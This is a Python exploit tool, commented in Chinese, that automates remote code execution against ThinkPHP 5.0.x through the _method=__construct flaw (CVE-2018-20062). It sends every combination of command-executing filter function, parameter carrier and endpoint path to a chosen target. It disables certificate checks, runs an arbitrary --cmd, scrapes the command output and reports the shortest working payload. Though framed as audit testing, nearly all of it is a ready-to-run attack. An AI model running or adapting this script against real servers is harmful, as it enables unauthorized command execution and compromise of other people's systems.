#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ThinkPHP _method RCE 完整测试矩阵脚本

背景：
    ThinkPHP 5.0.x CVE-2018-20062 的 _method=__construct RCE 有多种 payload 变体。
    不同 filter × method × 参数载体 × 路径 的组合可能产生不同结果。
    本脚本强制测试所有组合，避免审计遗漏。

使用方法：
    python thinkphp_rce_matrix.py --target https://example.com --token <JWT>
    python thinkphp_rce_matrix.py --target https://example.com --paths /api/home_api/ticket,/api/home_api/cancel
    python thinkphp_rce_matrix.py --target https://example.com --cmd "id" --output results.json

输出：
    - 控制台：实时显示每个组合的测试结果
    - JSON 文件：完整测试矩阵结果
    - 成功组合：标记 [SUCCESS] 并保存 PoC
"""
import argparse
import json
import re
import ssl
import time
import urllib.request
import urllib.parse
import urllib.error
from datetime import datetime
from itertools import product


# ============================================================
# 测试矩阵定义（强制全组合，不可删减）
# ============================================================

# filter 变体：可作为 Request::filter 的函数
FILTERS = [
    'system',        # 直接执行命令，输出到 stdout
    'passthru',      # 直接执行命令，输出原始数据
    'exec',          # 执行命令，返回最后一行
    'shell_exec',    # 执行命令，返回完整输出
    'assert',        # 执行 PHP 代码字符串（最灵活，可写文件/连数据库）
    'popen',         # 打开进程管道（需配合 fread，复杂）
]

# method 变体：决定 ThinkPHP 从哪个属性读参数
METHODS = [
    'get',           # 从 $_GET 读 → 配 get[]
    'post',          # 从 $_POST 读 → 配 post[]
    'cookie',        # 从 $_COOKIE 读 → 配 cookie[]
    'server',        # 从 $_SERVER 读 → 配 server[REQUEST_METHOD]
    'request',       # 从 $_REQUEST 读 → 配 request[]
    'env',           # 从 $_ENV 读 → 配 env[]
]

# 参数载体：与 method 一一对应
PARAM_KEYS = {
    'get':    'get[]',
    'post':   'post[]',
    'cookie': 'cookie[]',
    'server': 'server[REQUEST_METHOD]',
    'request':'request[]',
    'env':    'env[]',
}

# 默认测试路径（任何 /api/ 前缀路径通常都触发 Request 类）
DEFAULT_PATHS = [
    '/api/home_api/ticket',
    '/api/home_api/cancel',
    '/api/home_api/banner',
    '/api/home_api/notice',
    '/api/index/index',
    '/index.php/index/index/index',
    '/index.php/api/home_api/ticket',
]

# 测试命令（验证 RCE 是否成功）
DEFAULT_CMD = 'id'

# 成功指示词（命令输出特征）
SUCCESS_INDICATORS = [
    r'uid=\d+',
    r'gid=\d+',
    r'groups=\d+',
    r'<div class="echo">.*?uid=',
    r'www-data',
    r'root',
    r'/bin/',
    r'Linux',
]


def make_payload(filter_name, method, cmd):
    """
    根据 filter × method 组合生成 payload。

    对于 system/passthru/exec/shell_exec：直接传命令
    对于 assert：传 PHP 代码字符串 system("cmd")
    对于 popen：传 PHP 代码字符串（复杂，跳过或特殊处理）
    """
    param_key = PARAM_KEYS.get(method, f'{method}[]')

    if filter_name == 'assert':
        # assert 执行 PHP 代码字符串
        php_code = f'system("{cmd}")'
        encoded_code = urllib.parse.quote(php_code)
        return f'_method=__construct&filter[]={filter_name}&method={method}&{param_key}={encoded_code}'
    elif filter_name == 'popen':
        # popen 需要配合 fread，构造复杂 PHP 代码
        php_code = f'$h=popen("{cmd}","r");echo fread($h,8192);pclose($h);'
        encoded_code = urllib.parse.quote(php_code)
        return f'_method=__construct&filter[]={filter_name}&method={method}&{param_key}={encoded_code}'
    else:
        # system/passthru/exec/shell_exec 直接传命令
        encoded_cmd = urllib.parse.quote(cmd)
        return f'_method=__construct&filter[]={filter_name}&method={method}&{param_key}={encoded_cmd}'


def send_request(target, path, payload, token=None, timeout=15):
    """发送 HTTP 请求，返回 (status, headers, body, elapsed)"""
    url = target.rstrip('/') + path
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0',
        'Accept': '*/*',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Referer': target,
    }
    if token:
        headers['Cookie'] = f'__access_token={token}'

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    req = urllib.request.Request(
        url,
        data=payload.encode('utf-8'),
        method='POST',
        headers=headers
    )

    t0 = time.time()
    try:
        resp = urllib.request.urlopen(req, context=ctx, timeout=timeout)
        raw = resp.read()
        elapsed = time.time() - t0
        return resp.status, dict(resp.headers), raw, elapsed
    except urllib.error.HTTPError as e:
        raw = b''
        try:
            raw = e.read()
        except:
            pass
        elapsed = time.time() - t0
        return e.code, dict(e.headers) if e.headers else {}, raw, elapsed
    except Exception as e:
        elapsed = time.time() - t0
        return -1, {'Error': str(e)}, b'', elapsed


def extract_output(body_bytes):
    """从响应体提取命令输出"""
    body = body_bytes.decode('utf-8', errors='replace') if body_bytes else ''

    # 模式1：<div class="echo">...</div>（ThinkPHP debug 模式）
    m = re.search(r'<div class="echo">(.*?)</div>', body, re.S)
    if m:
        output = m.group(1).strip()
        # HTML 实体解码
        output = output.replace('&nbsp;', ' ').replace('&lt;', '<').replace('&gt;', '>')
        output = output.replace('&quot;', '"').replace('&amp;', '&').replace('&#39;', "'")
        return output, 'echo_div'

    # 模式2：<h1>...</h1>（assert 把返回值当错误消息）
    m = re.search(r'<h1>(.*?)</h1>', body, re.S)
    if m:
        output = m.group(1).strip()
        output = output.replace('&nbsp;', ' ').replace('&lt;', '<').replace('&gt;', '>')
        output = output.replace('&quot;', '"').replace('&amp;', '&').replace('&#39;', "'")
        if len(output) < 500:  # 排除长错误标题
            return output, 'h1_tag'

    # 模式3：直接在响应中匹配 uid= 模式
    m = re.search(r'(uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\).*?groups=\d+\([^)]+\))', body)
    if m:
        return m.group(1), 'direct_match'

    return '', 'none'


def check_success(output, body_str):
    """检查命令是否执行成功"""
    if not output:
        # 也检查完整响应体
        for pattern in SUCCESS_INDICATORS:
            if re.search(pattern, body_str):
                return True, re.search(pattern, body_str).group(0)
        return False, ''

    for pattern in SUCCESS_INDICATORS:
        m = re.search(pattern, output)
        if m:
            return True, m.group(0)

    return False, ''


def run_matrix(target, paths, cmd, token, delay=0.5, timeout=15):
    """运行完整测试矩阵"""
    results = []
    success_count = 0
    total = 0

    # 全组合：paths × filters × methods
    all_combos = list(product(paths, FILTERS, METHODS))
    total_planned = len(all_combos)

    print(f'=' * 70)
    print(f'ThinkPHP _method RCE 完整测试矩阵')
    print(f'=' * 70)
    print(f'目标: {target}')
    print(f'命令: {cmd}')
    print(f'路径数: {len(paths)}')
    print(f'Filter 数: {len(FILTERS)} ({", ".join(FILTERS)})')
    print(f'Method 数: {len(METHODS)} ({", ".join(METHODS)})')
    print(f'总组合数: {total_planned}')
    print(f'JWT Token: {"已提供" if token else "未提供（可能影响认证）"}')
    print(f'=' * 70)
    print()

    for i, (path, filter_name, method) in enumerate(all_combos, 1):
        total += 1
        payload = make_payload(filter_name, method, cmd)

        status, headers, raw, elapsed = send_request(target, path, payload, token, timeout)
        body_str = raw.decode('utf-8', errors='replace') if raw else ''
        output, extract_method = extract_output(raw)
        is_success, evidence = check_success(output, body_str)

        result = {
            'index': i,
            'path': path,
            'filter': filter_name,
            'method': method,
            'param_key': PARAM_KEYS.get(method, f'{method}[]'),
            'payload': payload,
            'status': status,
            'response_len': len(raw),
            'elapsed': round(elapsed, 3),
            'extract_method': extract_method,
            'output': output[:500] if output else '',
            'success': is_success,
            'evidence': evidence,
        }
        results.append(result)

        # 实时输出
        marker = '[SUCCESS]' if is_success else '[  FAIL]'
        print(f'{i:3d}/{total_planned} {marker} {path:35s} filter={filter_name:12s} method={method:8s} '
              f'status={status:3d} len={len(raw):6d} {elapsed:.2f}s')

        if is_success:
            success_count += 1
            print(f'         >>> 输出: {output[:200]}')
            print(f'         >>> PoC: {payload}')

        time.sleep(delay)

    print()
    print(f'=' * 70)
    print(f'测试完成')
    print(f'=' * 70)
    print(f'总组合数: {total}')
    print(f'成功数:   {success_count}')
    print(f'失败数:   {total - success_count}')
    print(f'成功率:   {success_count/total*100:.1f}%')
    print()

    # 输出成功组合汇总
    if success_count > 0:
        print(f'成功组合汇总（按 payload 长度排序，越短越优）:')
        print(f'-' * 70)
        successes = [r for r in results if r['success']]
        successes.sort(key=lambda x: len(x['payload']))
        for r in successes[:10]:
            print(f'  path={r["path"]:35s} filter={r["filter"]:12s} method={r["method"]:8s} '
                  f'len={len(r["payload"]):3d}')
            print(f'  payload: {r["payload"]}')
            print(f'  output:  {r["output"][:100]}')
            print()

    return results


def main():
    parser = argparse.ArgumentParser(description='ThinkPHP _method RCE 完整测试矩阵')
    parser.add_argument('--target', required=True, help='目标 URL，如 https://example.com')
    parser.add_argument('--token', help='JWT token（__access_token 的值）')
    parser.add_argument('--paths', help='逗号分隔的测试路径，默认内置 7 条')
    parser.add_argument('--cmd', default=DEFAULT_CMD, help=f'测试命令，默认: {DEFAULT_CMD}')
    parser.add_argument('--delay', type=float, default=0.5, help='请求间隔（秒），默认 0.5')
    parser.add_argument('--timeout', type=int, default=15, help='请求超时（秒），默认 15')
    parser.add_argument('--output', default='thinkphp_rce_matrix_results.json', help='结果输出 JSON 文件')
    args = parser.parse_args()

    paths = args.paths.split(',') if args.paths else DEFAULT_PATHS
    paths = [p.strip() for p in paths if p.strip()]

    results = run_matrix(args.target, paths, args.cmd, args.token, args.delay, args.timeout)

    # 保存结果
    output_data = {
        'target': args.target,
        'cmd': args.cmd,
        'timestamp': datetime.now().isoformat(),
        'summary': {
            'total': len(results),
            'success': sum(1 for r in results if r['success']),
            'fail': sum(1 for r in results if not r['success']),
        },
        'successes': [r for r in results if r['success']],
        'all_results': results,
    }

    with open(args.output, 'w', encoding='utf-8') as f:
        json.dump(output_data, f, ensure_ascii=False, indent=2)

    print(f'结果已保存到: {args.output}')
    print()

    # 输出最佳 PoC
    successes = [r for r in results if r['success']]
    if successes:
        successes.sort(key=lambda x: len(x['payload']))
        best = successes[0]
        print(f'最佳 PoC（最短 payload）:')
        print(f'  路径: {best["path"]}')
        print(f'  Payload: {best["payload"]}')
        print(f'  输出: {best["output"][:200]}')
    else:
        print('未发现可用的 RCE 组合。可能原因：')
        print('  1. ThinkPHP 版本已修复该漏洞')
        print('  2. WAF 拦截了 _method 或 filter 参数')
        print('  3. JWT token 无效或过期')
        print('  4. 路径不在 /api/ 前缀下')
        print('  5. PHP disable_functions 禁用了 system/exec 等')


if __name__ == '__main__':
    main()
